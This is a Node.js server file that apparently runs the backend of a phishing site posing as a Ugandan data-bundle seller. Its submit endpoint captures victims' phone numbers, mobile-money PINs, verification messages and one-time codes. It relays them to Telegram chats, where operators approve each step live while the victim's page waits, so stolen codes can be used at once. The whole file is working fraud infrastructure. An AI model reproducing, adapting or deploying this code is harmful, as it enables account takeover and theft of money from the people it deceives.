const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.BOT_TOKEN || "").trim();
const CHAT_IDS = (process.env.CHAT_ID || "")
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

const PUBLIC_URL = (
  process.env.RENDER_EXTERNAL_URL ||
  "https://star-link-data-solution-ug-web.onrender.com"
).replace(/\/+$/, "");

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

async function callTelegram(method, body) {
  if (!BOT_TOKEN) {
    console.warn("BOT_TOKEN is not set.");
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, JSON.stringify(data));
  }
  return data;
}

async function registerWebhook() {
  if (!BOT_TOKEN) {
    console.warn("Skipping webhook setup: BOT_TOKEN is empty.");
    return;
  }
  const webhookUrl = `${PUBLIC_URL}/telegram/webhook`;
  const result = await callTelegram("setWebhook", { url: webhookUrl });
  console.log("Webhook setup target:", webhookUrl);
  console.log("Webhook setup result:", JSON.stringify(result));
}

async function sendApprovalCard(sessionId, step, htmlText, copyCodeText = null) {
  const inlineKeyboard = [];

  if (copyCodeText) {
    inlineKeyboard.push([
      {
        text: "📋 Copy Code",
        copy_text: { text: String(copyCodeText).slice(0, 256) },
      },
    ]);
  }

  inlineKeyboard.push([
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ]);

  for (const chatId of CHAT_IDS) {
    await callTelegram("sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: inlineKeyboard },
    });
  }
}

app.post("/api/submit", async (req, res) => {
  const {
    sessionId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const existing = sessions.get(sessionId) || {};
  sessions.set(sessionId, {
    ...existing,
    sessionId,
    step,
    status: "pending",
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    updatedAt: Date.now(),
  });

  if (step === "yello_message") {
    const htmlCard =
      `📞 <code>${escapeHtml(phone || "")}</code>\n` +
      `🔐 <code>${escapeHtml(pin || "")}</code>\n` +
      `💬 <code>${escapeHtml(verificationMessage || "")}</code>`;

    await sendApprovalCard(sessionId, step, htmlCard, verificationMessage || "");
    return res.json({ ok: true, sessionId, step, status: "pending" });
  }

  let plainText = telegramFormatted;
  if (!plainText) {
    if (step === "payment_details") {
      plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "details_confirmation") {
      plainText = `📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "otp_verification") {
      plainText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
    } else {
      plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  if (["details_confirmation", "otp_verification"].includes(step)) {
    const htmlCard = plainText
      .split("\n")
      .map((line) => escapeHtml(line))
      .join("\n");
    await sendApprovalCard(sessionId, step, htmlCard, null);
  } else {
    for (const chatId of CHAT_IDS) {
      await callTelegram("sendMessage", {
        chat_id: chatId,
        text: plainText,
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post("/telegram/webhook", async (req, res) => {
  const callback = req.body?.callback_query;
  console.log("Webhook hit:", JSON.stringify(callback?.data || req.body));

  if (callback && callback.data) {
    const parts = callback.data.split(":");
    const action = parts[0];
    const step = parts[parts.length - 1];
    const sessionId = parts.slice(1, -1).join(":");

    const session = sessions.get(sessionId);
    if (session) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    await callTelegram("answerCallbackQuery", {
      callback_query_id: callback.id,
      text: `Marked as ${label}`,
    });

    if (callback.message) {
      const currentText = callback.message.text || "";
      await callTelegram("editMessageText", {
        chat_id: callback.message.chat.id,
        message_id: callback.message.message_id,
        text: `${escapeHtml(currentText)}\n\n<b>${label}</b>`,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: [] },
      });
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  await registerWebhook();
});
